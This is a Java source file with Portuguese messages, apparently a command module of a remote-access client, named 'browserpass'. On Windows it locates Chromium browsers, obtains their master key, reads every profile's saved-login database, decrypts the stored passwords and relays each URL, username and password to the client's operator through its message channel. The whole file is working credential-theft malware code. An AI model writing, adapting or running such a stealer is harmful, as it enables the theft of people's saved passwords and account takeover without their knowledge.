package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.command.ClientCommand;

import java.sql.Connection;
import java.sql.ResultSet;
import java.sql.Statement;
import java.util.List;

public class ClientCommandBrowserPass extends ClientCommand {

    public ClientCommandBrowserPass() {
        super("browserpass", "senhas");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (!System.getProperty("os.name").toLowerCase().contains("win")) {
            msg("> Disponível apenas no Windows.");
            return;
        }

        msg("> Extraindo senhas salvas dos navegadores...\n");

        List<ClientBrowserUtils.BrowserProfile> browsers = ClientBrowserUtils.findChromiumBrowsers();
        if (browsers.isEmpty()) {
            msg("Nenhum navegador Chromium encontrado.");
            return;
        }

        int totalPasswords = 0;

        for (ClientBrowserUtils.BrowserProfile browser : browsers) {
            byte[] masterKey = ClientBrowserUtils.getMasterKey(browser.userDataPath);
            List<String> profiles = ClientBrowserUtils.findProfiles(browser.userDataPath);

            for (String profile : profiles) {
                String profilePath = profile.isEmpty() ? browser.userDataPath : browser.userDataPath + "\\" + profile;
                String loginDataPath = profilePath + "\\Login Data";

                Connection conn = ClientBrowserUtils.connectDb(loginDataPath);
                if (conn == null) continue;

                Statement stmt = null;
                ResultSet rs = null;
                try {
                    stmt = conn.createStatement();
                    rs = stmt.executeQuery("SELECT origin_url, username_value, password_value FROM logins WHERE length(password_value) > 0");

                    StringBuilder sb = new StringBuilder();
                    sb.append("=== ").append(browser.name);
                    if (!profile.isEmpty()) sb.append(" [").append(profile).append("]");
                    sb.append(" ===\n");

                    int count = 0;
                    while (rs.next()) {
                        String url = rs.getString("origin_url");
                        String username = rs.getString("username_value");
                        byte[] encryptedPass = rs.getBytes("password_value");
                        String password = ClientBrowserUtils.decryptValue(encryptedPass, masterKey);

                        if (!username.isEmpty() || !password.isEmpty()) {
                            sb.append("  URL: ").append(truncate(url, 60)).append("\n");
                            sb.append("  Usuário: ").append(username).append("\n");
                            sb.append("  Senha: ").append(password).append("\n");
                            sb.append("  ---\n");
                            count++;
                        }
                    }

                    if (count > 0) {
                        sb.append("  Total: ").append(count).append(" credenciais\n");
                        msg(sb.toString());
                        totalPasswords += count;
                    }
                } catch (Exception e) {
                    msg("  Erro ao ler " + browser.name + ": " + e.getMessage());
                } finally {
                    ClientBrowserUtils.closeQuietly(rs);
                    ClientBrowserUtils.closeQuietly(stmt);
                    ClientBrowserUtils.closeQuietly(conn);
                }
            }
        }

        msg("> Total geral: " + totalPasswords + " senhas extraídas de " + browsers.size() + " navegador(es)");
    }

    private String truncate(String s, int max) {
        return s.length() > max ? s.substring(0, max) + "..." : s;
    }
}
